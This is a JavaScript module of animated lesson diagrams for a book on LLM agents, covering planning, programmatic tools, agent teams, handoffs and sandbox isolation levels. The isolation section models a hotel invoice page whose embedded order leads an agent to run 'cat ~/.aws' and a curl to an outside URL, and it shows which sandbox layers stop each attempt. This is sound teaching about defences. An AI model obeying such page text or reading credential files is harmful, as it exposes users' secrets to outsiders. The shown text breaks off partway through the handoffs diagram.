import { ALLOWED, COMMANDS, KERNEL, ORDER, OUTPUTS, PAGE } from "./film-isolation.mjs";

// The diagrams show one mechanism at a time. The corresponding films retain the full event traces
// and alternative settings. Within a diagram, a frame changes only the cells named in that frame.
const row =(name, part) => ({ name, part });
const cell = (id, title, detail = "") => ({ id, title, detail });
const bar = (id, row, column, span, title) => ({ ...cell(id, title), row, column, span });
const stage = (name, ...frames) => ({ name, frames });
// `sequence` sends a frame's transfers one after another; `hold` keeps the sentence back while the scene moves; `then`
// names the cells whose change is an effect of what the transfers carry, so they change once those have landed;
// `cascade` lists groups of cells that follow one cause in order, a `stagger` apart, from where the pill lands or,
// where nothing travels, from the frame's start. `names` lists the cells the sentence is about, which a phone keeps
// in view over the rest of what the frame changes (lesson-diagrams.mjs, followRows).
const frame = (caption, changes = {}, { during, links = [], time, transfers = [], sequence = false, hold, then = [],
  cascade = [], names } = {}) => ({ caption, during, changes, links, time, transfers, sequence, hold, then, cascade,
  names });
const state = (status, tone = "active", detail) => ({ status, tone, detail });
const move = (from, to, text) => ({ from, to, text });
// Agent Teams' pills go by right angles: down (or up) their own column, or down it to the lane under the mailboxes,
// along the lane and up the column they go to (lesson-diagram-motion.mjs), never across another member's rows.
const down = (from, to, text) => ({ ...move(from, to, text), path: "column" });
const byLane = (from, to, text) => ({ ...move(from, to, text), path: "lane" });
// Agent Teams: a member of the team, a piece of mail in a member's mailbox, an entry in a member's Session, and a
// task on the Board's list.
const member = (id, title, part, detail = "") => ({ ...cell(id, title, detail), kind: "member", part });
const mail = (id, owner, title, text) => ({ ...cell(id, title, text), kind: "mail", member: owner });
const entry = (id, owner, role, title, text = "") => ({ ...cell(id, title, text), kind: "entry", member: owner, role });
const task = (id, title, what, needs = "") => ({ ...cell(id, title), kind: "task", what, needs });
// An Agent That Edits Itself: a version of the tool in the archive's tree, `depth` diffs from the seed, on `row`.
const version = (id, depth, row, detail) => ({ ...cell(id, id, detail), kind: "version", depth, row });
// What the self-edit tree says while a child's line grows from the parent the archive drew.
const drawn = (parent) => `${parent} is drawn as parent.`;

// The team in Programmatic Tools, as members() and expense() return it in examples/20_programmatic.py.
export const programMembers = [["eli", 310], ["bo", 275], ["cy", 420]];
export const programCode = 'total = 0\nfor person in members():\n    row = expense(member=person)\n    total = total + row["amount"]\nresult = total';
const dollars = amount => "$" + amount.toLocaleString("en-US");
const capital = name => name[0].toUpperCase() + name.slice(1);
const word = n => ["zero", "one", "two", "three", "four", "five", "six", "seven"][n] ?? String(n);
const programTotal = programMembers.reduce((sum, [, amount]) => sum + amount, 0);
// What the user asks and the model answers in examples/20_programmatic.py, as it sends and prints them.
export const programAsk = "Total the approved expenses for my team.";
export const programAnswer = `Approved total: ${dollars(programTotal)}.`;
const shown = detail => state("", "quiet", detail);
const requests = n => `${n} model request${n === 1 ? "" : "s"}`;
// A Context row says who wrote it; a Tools item is a call and what it returned.
const message = (id, role, text, prose = role === "user") => ({ ...cell(id, text), role, prose });
const called = (id, text) => ({ ...cell(id, text), kind: "call" });
const expenseCall = name => `expense(member="${name}")`;
const programCalls = [
  ["members", "members()", programMembers.map(([name]) => name).join(" · ")],
  ...programMembers.map(([name, amount]) => [name, expenseCall(name), dollars(amount)]),
];
// One call: the model's request adds its call to Context; then the call goes up to Tools and its result comes down.
const oneCall = (n, name, call, result) => {
  const said = name === "members" ? "Tools reads the members, and **the list enters Context**, which builds every later request."
    : `Tools reads them, and **${result} enters Context**.`;
  return [
    frame(n === 1 ? "Request 1: the model asks for **the member list**." : `Request ${n}: the model asks for **${capital(name)}’s expenses**.`, {
      [`l-ask-${n}`]: shown(), "l-requests": shown(requests(n)),
    }),
    frame(said, { [`l-run-${n}`]: shown(`→ ${result}`), [`l-got-${n}`]: shown() }, {
      during: said, sequence: true,
      transfers: [move(`l-ask-${n}`, `l-run-${n}`, call), move(`l-run-${n}`, `l-got-${n}`, result)],
    }),
  ];
};

// Isolation Levels: the hotel page's order, as film-isolation.mjs plays it, at the first four levels of the lesson's
// table, from the one that shares most with the machine. Each level is the command's lines over the walls between it
// and the machine's kernel, outward. An attempt goes from its line to the first wall that refuses or answers it, or on
// to the machine's kernel. Under bubblewrap and Docker a line prints what the film recorded from this runtime; gVisor and a
// microVM are not in it, so their lines say what answers the call and print nothing.
export const isolationAttempts = [
  { id: "uname", film: "kernel", pill: "uname -r", reaches: "Answers" },
  { id: "cat", film: "files", pill: "cat ~/.aws", reaches: "Reads ~/.aws" },
  { id: "curl", film: "order", pill: `curl ${ORDER}` },
];
// A level's walls run from the command outward; `sandbox` names this runtime's backend for it, whose outputs the film
// holds; `answered` is what a level this runtime lacks says of the first call and of the rest.
export const isolationLevels = [
  { id: "p", level: "Process Sandbox", examples: "bubblewrap, Seatbelt", sandbox: "bwrap", host: "answers its system calls",
    walls: [["bubblewrap", "the machine’s files, read-only; no network but a proxy"]],
    refuses: { curl: "Refused · 403" }, way: "a kernel bug" },
  { id: "c", level: "Container", examples: "Docker", sandbox: "docker", host: "answers its system calls",
    walls: [["Docker", "its image and the workspace; network off"]],
    refuses: { cat: "No such file", curl: "No network" }, way: "a kernel bug" },
  { id: "g", level: "User-Space Kernel", examples: "gVisor", host: "few system calls, from gVisor",
    walls: [["gVisor", "answers system calls itself"]], way: "a bug in gVisor first",
    answered: ["Answered by gVisor, not the machine’s kernel", "Answered by gVisor first"] },
  { id: "m", level: "MicroVM", examples: "Firecracker, Docker Sandboxes", host: "under the hypervisor",
    walls: [["Its Own Kernel", "answers every system call"], ["Hypervisor", "all it shares with the machine"]],
    way: "a bug in the hypervisor", answered: ["Answered by its own kernel, not the machine’s", "Answered by its own kernel"] },
];
// Where an attempt stops: the machine's kernel when the film recorded that it reached it, else the first wall.
export const isolationStop = (level, attempt) =>
  level.sandbox && OUTPUTS[level.sandbox][attempt.film][1] ? `${level.id}-kernel` : `${level.id}-wall-0`;
const [here, elsewhere] = [isolationLevels.filter(level => level.sandbox), isolationLevels.filter(level => !level.sandbox)];
const isolationCells = [
  { ...cell("page", "hotel.example", PAGE), kind: "page", what: "Hotel Lumen’s July invoice" },
  ...isolationLevels.flatMap(level => [
    { ...cell(`${level.id}-head`, level.level, level.examples), kind: "head", level: level.id },
    ...isolationAttempts.flatMap((attempt, index) => [
      { ...cell(`${level.id}-${attempt.id}`, COMMANDS[attempt.film]), kind: "line", level: level.id },
      { ...cell(`${level.id}-${attempt.id}-out`, "", level.sandbox ? OUTPUTS[level.sandbox][attempt.film][0]
        : level.answered[Math.min(index, 1)]), kind: "out", level: level.id, note: !level.sandbox },
    ]),
    ...level.walls.map(([title, detail], index) => ({ ...cell(`${level.id}-wall-${index}`, title, detail), kind: "wall",
      level: level.id })),
    { ...cell(`${level.id}-kernel`, "Machine’s Kernel", level.host), kind: "kernel", level: level.id },
    { ...cell(`${level.id}-way`, "Way Out", capital(level.way)), kind: "way", level: level.id },
  ]),
];
// One attempt at some of the levels: each line appears, its pill leaves from under it, where its output will stand,
// goes to where the attempt stops and lands on the status that place takes, and then the output shows.
const isolationTry = (attempt, levels, caption, during) => {
  const changes = {}, transfers = [], then = [];
  for (const level of levels) {
    const [line, stop] = [`${level.id}-${attempt.id}`, isolationStop(level, attempt)];
    const reached = stop.endsWith("-kernel");
    // What answered the attempt before at this level goes quiet, so each place shows only the attempt now running.
    for (const place of [...level.walls.map((_, index) => `${level.id}-wall-${index}`), `${level.id}-kernel`])
      if (place !== stop) changes[place] = state("", "quiet");
    changes[line] = state("", "active");
    changes[stop] = reached ? state(attempt.reaches, "active")
      : level.sandbox ? state(level.refuses[attempt.id], "bad") : state("Answers", "active");
    changes[`${line}-out`] = state("", !level.sandbox ? "quiet" : reached ? "active" : "bad");
    transfers.push({ ...move(line, stop, attempt.pill), fromAnchor: `${line}-out`, toAnchor: "status" });
    then.push(`${line}-out`);
  }
  // An attempt starts under bubblewrap and Docker. What gVisor and a microVM answered to the attempt before goes
  // quiet then, so a frame about this runtime's sandboxes shows nothing of theirs; theirs runs next, beside the
  // answers bubblewrap and Docker gave, which stay to be compared.
  if (levels.every(level => level.sandbox))
    for (const level of isolationLevels.filter(level => !levels.includes(level)))
      for (const place of [...level.walls.map((_, index) => `${level.id}-wall-${index}`), `${level.id}-kernel`])
        changes[place] = state("", "quiet");
  // While gVisor and a microVM run it, where bubblewrap and Docker stopped the same attempt keeps its word unlit, so
  // only the levels now running stand out.
  else
    for (const level of here) {
      const stop = isolationStop(level, attempt);
      changes[stop] = state(stop.endsWith("-kernel") ? attempt.reaches : level.refuses[attempt.id], "quiet");
    }
  return frame(caption, changes, { during, transfers, then });
};
const [uname, cat, curl] = isolationAttempts;

// Handoffs: the roles of examples/52_handoffs.py, each its section of the system prompt and the tools a request offers
// while it is active, its own and then a transfer for each role it may hand to, as the example prints them.
export const HANDOFF_ROLES = [
  ["triage", "You are triage. Hand questions about expenses and refunds to policy, and changes to the report to "
    + "writer. Do not answer yourself.", ["transfer_to_policy", "transfer_to_writer"]],
  ["policy", "You are policy. Answer from the expense policy, which read_policy returns. Hand changes to the report "
    + "to writer.", ["read_policy", "transfer_to_triage", "transfer_to_writer"]],
  ["writer", "You are writer. Change the July report with the draft tools, then say what changed.",
    ["read_draft", "add_to_draft", "transfer_to_policy"]],
];
export const HANDOFF_ANSWERS = ["It was rejected under the expense policy: hotel refunds need an itemized receipt, "
  + "and a card statement is not one.", "Added it to the July report."];
// What each request sends, as examples/52_handoffs.py sends it: the agent's system prompt with the active role's
// section after it, the tools it offers, and the history, every message of the conversation so far, a call as its
// tool's name and its arguments. `HANDOFF_SENT` is each request's role and how many of the history's messages it
// carries, after the system prompt.
export const HANDOFF_SYSTEM = "You help with expense reports.";
export const HANDOFF_HISTORY = [
  ["user", "Why was my hotel refund rejected?"],
  ["assistant", "transfer_to_policy({})"],
  ["tool", '{"from": "triage", "to": "policy"}'],
  ["assistant", 'read_policy({"topic": "hotel"})'],
  ["tool", "hotel refunds need an itemized receipt, and a card statement is not one"],
  ["assistant", HANDOFF_ANSWERS[0]],
  ["user", "Add it to the July report"],
  ["assistant", "transfer_to_writer({})"],
  ["tool", '{"from": "policy", "to": "writer"}'],
  ["assistant", `add_to_draft({"line": "${HANDOFF_ANSWERS[0]}"})`],
  ["tool", '{"month": "July", "lines": 1}'],
];
export const HANDOFF_SENT = [["triage", 1], ["policy", 3], ["policy", 5], ["policy", 7], ["writer", 9], ["writer", 11]];
// A role, each tool it is offered, and a place of the runtime's under the three: what you wrote last, the extension's
// state and the reply's batch, one at a time. Under them the Request panel: what the next request sends, the active
// role's section and its tools, each role's in one place, and the history, the messages each request adds after
// those of the one before (`sent-N`).
const role = (id, section) => ({ ...cell(id, capital(id)), kind: "role", section });
const offered = (owner, name) => ({ ...cell(`${owner}-${name}`, name), kind: "tool", member: owner });
const place = (id, title, detail = "") => ({ ...cell(id, title, detail), kind: "place" });
const reply = (id, title) => ({ ...cell(id, title), kind: "reply" });
const sentRole = (id, part) => ({ ...cell(`sent-${part}-${id}`, id), kind: `sent-${part}`, of: id });
const sentGroup = n => ({ ...cell(`sent-${n}`, `Request ${n}`), kind: "sent",
  earlier: HANDOFF_SENT[n - 2]?.[1] ?? 0, said: HANDOFF_HISTORY.slice(HANDOFF_SENT[n - 2]?.[1] ?? 0, HANDOFF_SENT[n - 1][1])
    .map(([speaker, text]) => ({ role: speaker, text, prose: speaker === "user" || (speaker === "assistant" && !text.endsWith(")")) })) });
// What the active role does and what changes with it: its head and its tools light, every other role's go quiet.
const activeRole = name => Object.fromEntries(HANDOFF_ROLES.flatMap(([id, , tools]) => [
  [id, id === name ? state("Active", "active", "") : state("", "quiet", "")],
  ...tools.map(tool => [`${id}-${tool}`, state("", id === name ? "active" : "quiet", "")])]));
const roleCells = name => [name, ...HANDOFF_ROLES.find(([id]) => id === name)[2].map(tool => `${name}-${tool}`)];
// Request `n` as it is sent, in the panel: its number and how many messages it carries; the role's section and tools,
// marked where the role is new, the last role's gone; and the messages it adds, marked. The next frame clears the
// marks (settled): the messages the last request added stay `active`, the latest, which is all a phone shows of
// the history, under how many came before; the earlier ones go `quiet` with the next request.
const sent = n => {
  const [name, count] = HANDOFF_SENT[n - 1], [before] = HANDOFF_SENT[n - 2] ?? [];
  return {
    sent: state(`Request ${n}`, "active", `${count + 1} messages`),
    ...(name === before ? {} : Object.fromEntries(HANDOFF_ROLES.flatMap(([id]) => ["section", "tools"].map(part =>
      [`sent-${part}-${id}`, id === name ? state("", "ok", "") : state("", "idle", "")])))),
    ...(n > 1 ? { [`sent-${n - 1}`]: shown("") } : {}),
    [`sent-${n}`]: state("", "ok", ""),
  };
};
const sentCells = n => Object.keys(sent(n)).filter(key => !key.startsWith("sent-") || sent(n)[key].tone === "ok");
const settled = n => ({
  ...(HANDOFF_SENT[n - 1][0] === HANDOFF_SENT[n - 2]?.[0] ? {} : Object.fromEntries(["section", "tools"].map(part =>
    [`sent-${part}-${HANDOFF_SENT[n - 1][0]}`, shown("")]))),
  [`sent-${n}`]: state("", "active", ""),
});

export const lessonDiagrams = {
  // examples/18_planning.py, frame by frame: steps a and b read sources A and B, and compare needs both. is_fresh
  // accepts a read that runs through September 30. A's first export stops on August 31, so a fails and the
  // comparison is refused; revising a resets a and compare, b stays verified, and the refreshed A passes.
  // tests/book_multi_agent_examples.test.mjs runs the example and compares.
  planning: {
    title: "Two Expense Sources, Checked for July to September",
    cells: [
      cell("source-a", "Read Source A", "Expense records"),
      cell("source-b", "Read Source B", "Expense records"),
      cell("compare", "Compare Totals"),
    ],
    links: [["source-a", "compare"], ["source-b", "compare"]],
    stages: [
      stage("Source records",
        frame("Both sources must cover **July through September** before their totals can be compared.", {
          compare: state("Waiting for both reads", "quiet"),
        })),
      stage("Date checks",
        frame("A’s read runs without error, but its export stops on **August 31**, so **its check fails**.", {
          "source-a": { ...state("Check failed", "bad", "Through August 31"), coverage: 2 / 3 },
        }, { during: "**Checking A’s dates**" }),
        frame("B reaches **September 30** and passes. Only one of the two reads is verified.", {
          "source-b": { ...state("Verified", "ok", "Through September 30"), coverage: 1 },
          compare: state("Waiting for Source A", "quiet"),
        }, { links: [1], during: "**Checking B’s dates**" })),
      stage("Refused",
        frame("The model asks for the comparison anyway. **The plan refuses it**, so its tool never runs.", {
          compare: state("Refused", "bad", "dependencies are not verified"),
        }, { links: [1] })),
      stage("Refresh",
        frame("The model revises A to read a fresh export, which resets A and the comparison. **B’s verified read stands**.", {
          "source-a": { ...state("Pending", "quiet", "Revised: a fresh export"), coverage: 0 },
          compare: state("Waiting for Source A", "quiet", ""),
        }, { links: [1], during: "**Revising A**" })),
      stage("Comparison",
        frame("The fresh export reaches **September 30** and passes. With both reads verified, the comparison can start.", {
          "source-a": { ...state("Verified", "ok", "Through September 30"), coverage: 1 }, compare: state("Ready"),
        }, { links: [0, 1], during: "**Checking A’s dates**" }),
        frame("The totals agree, **$18,240 in each source**, so the comparison passes its check too.", {
          compare: state("Verified", "ok", "$18,240 each"),
        }, { links: [0, 1] })),
    ],
  },
  program: {
    title: "One Total for Three Team Members’ Expenses",
    // For a title set outside the figure: what the figure compares.
    code: programCode,
    cells: [
      message("l-user", "user", programAsk),
      ...programCalls.flatMap(([, call, result], index) => [
        message(`l-ask-${index + 1}`, "assistant", `tool_calls: ${call}`),
        called(`l-run-${index + 1}`, call),
        message(`l-got-${index + 1}`, "tool", result),
      ]),
      message("l-sum", "assistant", `${programMembers.map(([, amount]) => dollars(amount)).join(" + ")} = ${dollars(programTotal)}`),
      { ...cell("l-requests", "", requests(0)), kind: "count" },
      message("r-user", "user", programAsk),
      message("r-ask", "assistant", "tool_calls: run_program(code)"),
      { ...cell("r-run", "run_program(code)"), kind: "program" },
      message("r-got", "tool", `${dollars(programTotal)} · ${programCalls.length} calls`),
      message("r-answer", "assistant", programAnswer, true),
      { ...cell("r-requests", "", requests(0)), kind: "count" },
    ],
    stages: [
      stage("One call at a time",
        frame(`The user asks for **one total** for ${word(programMembers.length)} team members’ approved expenses.`, { "l-user": shown() }),
        ...programCalls.flatMap(([name, call, result], index) => oneCall(index + 1, name, call, result)),
        frame(`Request ${programCalls.length + 1}: the model adds the ${word(programMembers.length)} amounts **itself**.`, {
          "l-sum": shown(), "l-requests": shown(requests(programCalls.length + 1)),
        })),
      stage("One program",
        frame("The same task again. This time the model writes **one program**.", { "r-user": shown() },
          { during: "The same task again. This time the model writes **one program**.", hold: 900 }),
        frame("Request 1: the model asks Tools to **run the program**.", { "r-ask": shown(), "r-requests": shown(requests(1)) }),
        frame("Tools runs the program. The program calls members() and expense() **itself**.", { "r-run": shown() }, {
          during: "Tools runs the program. The program calls members() and expense() **itself**.",
          transfers: [move("r-ask", "r-run", "run_program(code)")],
        }),
        frame(`**Only its result** enters Context: the total and ${word(programCalls.length)} calls.`, { "r-got": shown() }, {
          during: `**Only its result** enters Context: the total and ${word(programCalls.length)} calls.`,
          transfers: [move("r-run", "r-got", `${dollars(programTotal)} · ${programCalls.length} calls`)],
        }),
        frame("Request 2: the model **answers**.", { "r-answer": shown(), "r-requests": shown(requests(2)) })),
      // The five, then the two, as the sentence says them: on a phone, where the two columns stand apart, the view ends
      // on the two (followCells), and the five has stood in view since request 5.
      stage("Compare",
        frame(`The same ${dollars(programTotal)}: **${word(programCalls.length + 1)} requests** with every row in Context, or **two** with only the result.`, {
          "l-requests": state("", "active", requests(programCalls.length + 1)), "r-requests": state("", "active", requests(2)),
        }, { cascade: [["l-requests"], ["r-requests"]] })),
    ],
  },
  // examples/53_agent_team.py, frame by frame: a lead, a checker and a drafter over one Board, with max_running=1, so
  // one teammate runs at a time. The checker's claim of T3 is refused and it goes idle; the drafter claims and
  // publishes T1 and T2, then messages the checker, which is idle: the message waits for the run slot, then starts the
  // checker's second run on the same Session, which claims and publishes T3. A slot passes to the teammate waiting for
  // it in the frame its run ends, as Team._next does, and the lead's runs take none. Each run that ends reaches the lead
  // as an idle notice, through the lead's mailbox into its Session, and wakes the lead: twice it has nothing to do and
  // answers "Waiting for the team.", as the example prints; the third brings the shutdowns, then the answer the
  // example's result opens with, "July report ready.", which stands on the lead.
  // tests/book_multi_agent_examples.test.mjs runs the example and compares.
  teams: {
    title: "The July Report, Drafted and Checked by a Team",
    cells: [
      member("lead", "Lead", "loop"),
      member("checker", "Checker", "multi", "Not added yet"),
      member("drafter", "Drafter", "multi", "Not added yet"),
      // The lead's thread waits for its mail, so each idle notice goes on into the lead's Session as soon as it
      // arrives: it passes through this row and never stands in it.
      mail("lead-mail", "lead", "[Teammate idle]", ""),
      mail("checker-mail", "checker", "from: drafter", "travel total includes the refund"),
      entry("lead-task", "lead", "user", "Prepare the July report"),
      entry("lead-heard-1", "lead", "notice", "[Teammate idle] checker", "T3 needs T1 and T2 first; I will check once they are published."),
      entry("lead-said-1", "lead", "assistant", "Waiting for the team."),
      entry("lead-heard-2", "lead", "notice", "[Teammate idle] drafter", "Drafted travel (840) and meals (210)."),
      entry("lead-said-2", "lead", "assistant", "Waiting for the team."),
      entry("lead-heard-3", "lead", "notice", "[Teammate idle] checker", "Totals check: 1050. Travel 840 includes the 60 refund."),
      entry("checker-task", "checker", "user", "Check T3 once T1 and T2 are published"),
      entry("checker-refused", "checker", "tool", "claim_task T3 refused", "dependencies are not completed"),
      entry("checker-note", "checker", "notice", "[Team message] from drafter", "travel total includes the refund"),
      entry("drafter-task", "drafter", "user", "Draft T1 and T2, then tell the checker"),
      task("t1", "T1", "Draft the travel section"),
      task("t2", "T2", "Draft the meals section"),
      task("t3", "T3", "Check the report totals", "needs T1, T2"),
    ],
    // One pill at most travels in a step, and it carries the step's one call: parallel calls are one pill ("claim T1,
    // T2"). A task shows its owner, not the revision a claim names, which this lesson does not need. A call that only
    // makes something appear, as add_teammate does, shows on its caller, and what it makes fades in a stagger later.
    // What a pill causes changes as it lands (`then`, `cascade`), never before. A row a Session gains is marked as it
    // arrives, a refusal as a failure's, and its mark clears in a frame after, though never in one that changes only
    // the lead or names the Board's tasks, so a phone keeps what a frame names in view, not a mark it clears. A frame
    // that says the lead waits for mail names its mailbox, and the claim that succeeds the tasks its sentence names.
    stages: [
      stage("Tasks",
        frame("The lead creates **three tasks** on the Board. T3 needs T1 and T2, so no one can claim it yet.", {
          lead: state("Running", "active", "create_task × 3"), "lead-task": state("", "ok"),
          t1: state("Pending", "quiet", "no owner"), t2: state("Pending", "quiet", "no owner"),
          t3: state("Pending", "quiet", "no owner"),
        }, { transfers: [down("lead", "t1", "create_task × 3")], cascade: [["t1"], ["t2"], ["t3"]] }),
        frame("It adds a checker, then a drafter, each with **a Session of its own**. The checker takes **the run slot**, so the drafter waits.", {
          lead: state("Running", "active", "add_teammate × 2"),
          checker: state("Running", "active", ""), drafter: state("Waiting", "quiet", ""), "lead-task": shown(),
          "checker-task": state("", "ok"), "drafter-task": state("", "ok"),
        }, { cascade: [["lead"], ["checker", "checker-task"], ["drafter", "drafter-task"]] })),
      stage("Refused",
        frame("With its teammates added, the lead’s run ends. It **waits for mail**: each teammate’s run that ends reaches it as an idle notice.", {
          lead: state("Waiting for mail", "quiet", ""),
        }, { names: ["lead", "lead-mail"] }),
        frame("The checker tries to claim T3. **The Board refuses**, since T1 and T2 are not completed, and the error enters the checker’s Session.", {
          checker: state("Running", "active", "claim_task T3"), "checker-task": shown(), "checker-refused": state("", "bad"),
        }, { transfers: [down("checker", "t3", "claim T3")], then: ["checker-refused"] }),
        // The slot passes as the checker's run ends: the drafter starts in the same frame, before the lead hears.
        frame("With nothing it can do, the checker ends its run and **goes idle**. That frees the run slot, and **the drafter takes it**.", {
          checker: state("Idle", "quiet", ""), drafter: state("Running", "active", ""), "checker-refused": shown(),
          "drafter-task": shown(),
        }, { cascade: [["checker"], ["drafter"]] }),
        frame("The checker’s answer reaches the lead as an **idle notice** and **wakes it**. The lead’s own runs take **no slot**.", {
          "lead-heard-1": state("", "ok"), lead: state("Running", "active", ""),
        }, { transfers: [byLane("checker", "lead-heard-1", "idle notice")], then: ["lead-heard-1", "lead"],
          cascade: [["lead-heard-1"], ["lead"]] }),
        frame("The lead has nothing to do yet. It answers **“Waiting for the team.”** and waits for mail again.", {
          "lead-heard-1": shown(), "lead-said-1": state("", "ok"), lead: state("Waiting for mail", "quiet", ""),
        }, { cascade: [["lead-heard-1", "lead-said-1"], ["lead"]], names: ["lead", "lead-said-1", "lead-mail"] })),
      stage("Drafts",
        frame("The drafter claims **T1 and T2**, and the Board records it as **their owner**.", {
          drafter: state("Running", "active", "claim_task × 2"), "lead-said-1": shown(),
          t1: state("Running", "active", "drafter"), t2: state("Running", "active", "drafter"),
        }, { transfers: [down("drafter", "t1", "claim T1, T2")], cascade: [["t1"], ["t2"]] }),
        frame("It publishes **both sections**, travel 840 and meals 210, to the Board; each task completes in the same transaction as its section.", {
          drafter: state("Running", "active", "publish_task × 2"),
          t1: state("Completed", "ok", "drafter"), t2: state("Completed", "ok", "drafter"),
        }, { transfers: [down("drafter", "t1", "publish T1, T2")], cascade: [["t1"], ["t2"]] })),
      stage("Mail",
        frame("The drafter writes to the idle checker; the message **waits in its mailbox**, and the checker waits for the slot.", {
          drafter: state("Running", "active", "send_message"), "checker-mail": state("", "active"),
          checker: state("Waiting", "quiet", ""),
        }, { transfers: [byLane("drafter", "checker-mail", "send_message")], then: ["checker"] }),
        frame("The drafter’s run ends, and it **goes idle**. That frees the slot again, and **the checker takes it** for its second run.", {
          drafter: state("Idle", "quiet", ""), checker: state("Running", "active", ""),
        }, { cascade: [["drafter"], ["checker"]] })),
      stage("Wake",
        // The note rises from the mailbox into the Session's last row, just over it: the checker's second run, holding
        // the slot since the drafter went idle, takes it in before its first request. The lead hears of the drafter's
        // run as it does: the two go on at once (Team._run sends the idle notice as the slot is handed on).
        frame("The checker’s second run first takes the message from the mailbox into its Session, as **a notice**.", {
          "checker-mail": state("", "idle"), "checker-note": state("", "ok"),
        }, { transfers: [down("checker-mail", "checker-note", "notice")] }),
        frame("Meanwhile the drafter’s answer **wakes the lead** the same way, as an idle notice.", {
          "lead-heard-2": state("", "ok"), lead: state("Running", "active", ""), "checker-note": shown(),
        }, { transfers: [byLane("drafter", "lead-heard-2", "idle notice")], then: ["lead-heard-2", "lead"],
          cascade: [["lead-heard-2"], ["lead"]] }),
        frame("The totals have not come, so the lead again answers **“Waiting for the team.”**", {
          "lead-heard-2": shown(), "lead-said-2": state("", "ok"), lead: state("Waiting for mail", "quiet", ""),
        }, { cascade: [["lead-heard-2", "lead-said-2"], ["lead"]], names: ["lead", "lead-said-2", "lead-mail"] }),
        frame("The checker’s Session still holds its task and the refusal. T1 and T2 are completed now, so **its claim of T3 succeeds**.", {
          checker: state("Running", "active", "claim_task T3"),
          t3: state("Running", "active", "checker"),
        }, { transfers: [down("checker", "t3", "claim T3")],
          names: ["t1", "t2", "t3", "checker-task", "checker-refused"] })),
      stage("Done",
        frame("The checker publishes the totals, **840 + 210 = 1050**, and T3 completes in the same transaction.", {
          checker: state("Running", "active", "publish_task T3"), "lead-said-2": shown(),
          t3: state("Completed", "ok", "checker"),
        }, { transfers: [down("checker", "t3", "publish T3")] }),
        frame("The checker goes idle, and its notice wakes the lead with **Totals check: 1050**.", {
          checker: state("Idle", "quiet", ""), "lead-heard-3": state("", "ok"), lead: state("Running", "active", ""),
        }, { transfers: [byLane("checker", "lead-heard-3", "idle notice")], then: ["lead-heard-3", "lead"],
          cascade: [["lead-heard-3"], ["lead"]] }),
        frame("The lead **shuts both teammates down**.", {
          lead: state("Running", "active", "shutdown_teammate × 2"), "lead-heard-3": shown(),
          checker: state("Stopped", "quiet", ""), drafter: state("Stopped", "quiet", ""),
        }, { cascade: [["lead", "lead-heard-3"], ["checker"], ["drafter"]] }),
        // The answer stands on the lead, not in a row of its own: a seventh row would push the lanes 29px down, past
        // the room a 360x780 phone has for a member and the lane (tests/book_fit.test.mjs).
        frame("Then it answers **“July report ready.”**", {
          lead: state("Answered", "ok", "July report ready."),
        })),
    ],
  },
  // examples/52_handoffs.py, request by request: one conversation, three roles, and the active role in the handoffs
  // extension's state. Each request carries the active role's section and offers its tools over the same history, as
  // the Request panel shows it; a transfer is a tool call, and the role changes only once its whole batch is saved,
  // with the state, so the second question starts with policy. One pill travels a step: the reply's call, from the
  // tool it calls, or its answer, from the role, down the role's column into the reply. A frame that sends a request
  // changes the panel alone, so a phone, which stands the panel under the roles, shows it whole.
  // tests/book_multi_agent_examples.test.mjs runs the example and compares.
  handoffs: {
    title: "One Conversation Passed From Role to Role",
    cells: [
      ...HANDOFF_ROLES.flatMap(([id, section, tools]) => [role(id, section), ...tools.map(tool => offered(id, tool))]),
      place("you", "You"),
      place("state", "Handoffs State", "the active role, saved with each batch"),
      reply("call-1", "transfer_to_policy()"),
      reply("call-2", "read_policy(\"hotel\")"),
      reply("answer-1", HANDOFF_ANSWERS[0]),
      reply("call-3", "transfer_to_writer()"),
      reply("call-4", "add_to_draft(policy’s answer)"),
      reply("answer-2", HANDOFF_ANSWERS[1]),
      { ...cell("sent", "What the Request Sends"), kind: "request" },
      ...HANDOFF_ROLES.flatMap(([id]) => [sentRole(id, "section"), sentRole(id, "tools")]),
      ...HANDOFF_SENT.map((_, index) => sentGroup(index + 1)),
    ],
    stages: [
      stage("Triage first",
        frame("You ask why your hotel refund was rejected. The state starts at **triage**.", {
          you: state("", "active", "Why was my hotel refund rejected?"), state: state("triage", "active"),
          ...activeRole("triage"),
        }, { cascade: [["you"], ["state"], roleCells("triage")] }),
        frame("**Request 1** carries triage’s section and tools, **a transfer for each role**.", sent(1),
          { names: sentCells(1) })),
      stage("Hand it on",
        frame("Triage cannot read the policy, so it calls **transfer_to_policy**.", {
          ...settled(1), "call-1": state("Running", "active", ""),
        }, { transfers: [down("triage-transfer_to_policy", "call-1", "transfer_to_policy()")], then: ["call-1"] }),
        // The move waits for the end of the batch: the result returns under triage, and the role changes as the batch
        // is saved.
        frame("Its result **names the move**, from triage to policy, which waits.", {
          "call-1": state("Returned", "ok", "→ {\"from\": \"triage\", \"to\": \"policy\"}"),
        }, { names: ["call-1"] }),
        frame("The reply is saved as one **batch**, with the state: it names **policy**.", {
          "call-1": state("Saved", "ok", "→ {\"from\": \"triage\", \"to\": \"policy\"}"), state: state("policy", "active"),
          ...activeRole("policy"),
        }, { cascade: [["call-1"], ["state"], roleCells("triage"), roleCells("policy")], names: ["state", "call-1"] })),
      stage("Policy answers",
        frame("**Request 2** swaps in policy’s section and tools over **the same history**.", sent(2),
          { names: sentCells(2) }),
        frame("Policy calls **read_policy**, which only it has.", {
          ...settled(2), "call-1": state("", "idle", ""),
          "call-2": state("Saved", "ok", "→ hotel refunds need an itemized receipt, and a card statement is not one"),
        }, { transfers: [down("policy-read_policy", "call-2", "read_policy(\"hotel\")")], then: ["call-2"] }),
        frame("No transfer in that batch, so policy stays: **request 3** adds it.", sent(3), { names: sentCells(3) }),
        frame("Its reply is policy’s **answer** to you.", {
          ...settled(3), "call-2": state("", "idle", ""), "answer-1": state("Answered", "ok", ""),
        }, { transfers: [down("policy", "answer-1", "answer")], then: ["answer-1"] })),
      stage("The next question",
        frame("You ask to add it to the July report; the state still names **policy**.", {
          you: state("", "active", "Add it to the July report"), "answer-1": state("", "idle", ""),
        }, { cascade: [["you"], ["answer-1"]], names: ["you", "state"] }),
        frame("So **request 4** starts with policy, your words last in its history.", sent(4),
          { names: sentCells(4) }),
        frame("The report is writer’s work, so policy calls **transfer_to_writer**.", {
          ...settled(4), "call-3": state("Running", "active", ""),
        }, { transfers: [down("policy-transfer_to_writer", "call-3", "transfer_to_writer()")], then: ["call-3"] }),
        frame("Once that batch is saved, with the state, **writer is active**.", {
          "call-3": state("Saved", "ok", "→ {\"from\": \"policy\", \"to\": \"writer\"}"), state: state("writer", "active"),
